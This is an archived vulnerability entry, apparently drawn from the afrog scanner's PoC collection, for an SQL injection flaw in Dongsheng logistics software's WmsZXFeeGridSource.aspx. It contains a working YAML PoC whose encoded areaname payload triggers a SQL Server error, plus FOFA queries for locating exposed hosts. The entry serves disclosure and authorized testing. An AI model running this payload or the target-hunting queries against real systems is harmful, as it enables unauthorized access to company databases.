---
title: 'dongshengwuliu-wmszxfeegridsource-sqli: 东胜物流软件 WmsZXFeeGridSource.aspx SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 东胜
product: 东胜物流管理软件
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dongshengwuliu-wmszxfeegridsource-sqli.yaml
biupoc_url: https://poc.biu.life/ti/w7_tYRaMrjfxFly1R4hlq7DRvkegj4Fzfg5XcPFxuV9Pr5edZhwdQUk7pJXRDIDXXwUfEvgo-lzce6KT5FErKfkhVB02_m5OGa7KAcY_SHVu3YMx5tHOK43UbYtOA0dNH1vFYEG9XjxV_xcO7y15jWHdwGDuKfdL2w
references:
- https://mrxn.net/jswz/dongsheng-WmsZXFeeGridSource-sqli.html
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://github.com/adysec/POC
- https://cn-sec.com/archives/5072167.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# dongshengwuliu-wmszxfeegridsource-sqli: 东胜物流软件 WmsZXFeeGridSource.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/w7_tYRaMrjfxFly1R4hlq7DRvkegj4Fzfg5XcPFxuV9Pr5edZhwdQUk7pJXRDIDXXwUfEvgo-lzce6KT5FErKfkhVB02_m5OGa7KAcY_SHVu3YMx5tHOK43UbYtOA0dNH1vFYEG9XjxV_xcO7y15jWHdwGDuKfdL2w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：东胜物流管理软件
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

东胜物流软件是青岛东胜伟业软件有限公司一款集订单管理、仓库管理、运输管理等多种功能于一体的物流管理软件。东胜物流信息管理系统 WmsZXFeeGridSource.aspx 存在SQL注入漏洞，攻击者可以通过该漏洞获取数据库敏感信息fofa: body="FeeCodes/CompanysAdapter.aspx" || body="dhtmlxcombo_whp.js" || body="dongshengsoft" || body="theme/dhtmlxcombo.css"

## PoC

```yaml
id: dongshengwuliu-wmszxfeegridsource-sqli

info:
  name: 东胜物流软件 WmsZXFeeGridSource.aspx SQL注入漏洞
  author: avic123
  severity: high
  verified: true
  description: |
    东胜物流软件是青岛东胜伟业软件有限公司一款集订单管理、仓库管理、运输管理等多种功能于一体的物流管理软件。东胜物流信息管理系统 WmsZXFeeGridSource.aspx 存在SQL注入漏洞，攻击者可以通过该漏洞获取数据库敏感信息
    fofa: body="FeeCodes/CompanysAdapter.aspx" || body="dhtmlxcombo_whp.js" || body="dongshengsoft" || body="theme/dhtmlxcombo.css"
  reference:
    - https://cn-sec.com/archives/4274921.html
  tags: dongshengwuliu,sqli
  created: 2025/08/18

rules:
  r0:
    request:
      method: GET
      path: /WMS_ZX/WmsZXFeeGridSource.aspx?areaname=%20%20%20%20%5c%75%30%30%33%31%5c%75%30%30%32%37%5c%75%30%30%36%31%5c%75%30%30%36%65%5c%75%30%30%36%34%5c%75%30%30%32%30%5c%75%30%30%33%31%5c%75%30%30%33%63%5c%75%30%30%34%30%5c%75%30%30%34%30%5c%75%30%30%35%36%5c%75%30%30%34%35%5c%75%30%30%35%32%5c%75%30%30%35%33%5c%75%30%30%34%39%5c%75%30%30%34%66%5c%75%30%30%34%65%5c%75%30%30%32%64%5c%75%30%30%32%64%20%20%20%20&read=%20%20%20%20areaname%20%20%20%20
    expression: response.status == 500 && response.body.bcontains(b"Microsoft SQL Server") && response.body.bcontains(b"SqlException:")

expression: r0()
```

独立文件：[`pocs/2025/2025_dongshengwuliu-wmszxfeegridsource-sqli-东胜物流软件-wmszxfeegridsource-aspx-sql注入漏洞.yaml`](../../pocs/2025/2025_dongshengwuliu-wmszxfeegridsource-sqli-东胜物流软件-wmszxfeegridsource-aspx-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dongshengwuliu-wmszxfeegridsource-sqli.yaml
- https://mrxn.net/jswz/dongsheng-WmsZXFeeGridSource-sqli.html
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://github.com/adysec/POC
- https://cn-sec.com/archives/5072167.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
